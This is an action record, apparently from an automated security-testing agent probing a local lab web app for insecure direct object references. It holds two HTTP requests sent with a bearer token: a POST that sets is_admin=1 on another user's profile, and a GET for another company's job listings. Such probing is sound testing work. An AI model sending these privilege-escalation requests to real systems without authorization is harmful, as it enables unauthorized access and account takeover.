# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"post_other_profile","params":{"form":{"is_admin":"1","name":"idor-probe"},"headers":{"Cookie":"access_token=\"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwiZXhwIjoxNzk2MzY2ODkzfQ.6_0xzTqgf0k7doCHXjU9-NeeTw5el98oEkB79xT-k7I\""},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:33051/edit_profile/2"},"reason":"验证写入路径是否同样校验对象归属（GET 已返 401）","tool_name":"do_http_request"},{"identifier":"read_company2_jobs","params":{"headers":{"Cookie":"access_token=\"Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwiZXhwIjoxNzk2MzY2ODkzfQ.6_0xzTqgf0k7doCHXjU9-NeeTw5el98oEkB79xT-k7I\""},"method":"GET","save-packet":true,"timeout":10,"url":"http://127.0.0.1:33051/company/2/jobs"},"reason":"检查能否越权读取其他公司职位页","tool_name":"do_http_request"}],"identifier":"cross_company_idor_check"}
```

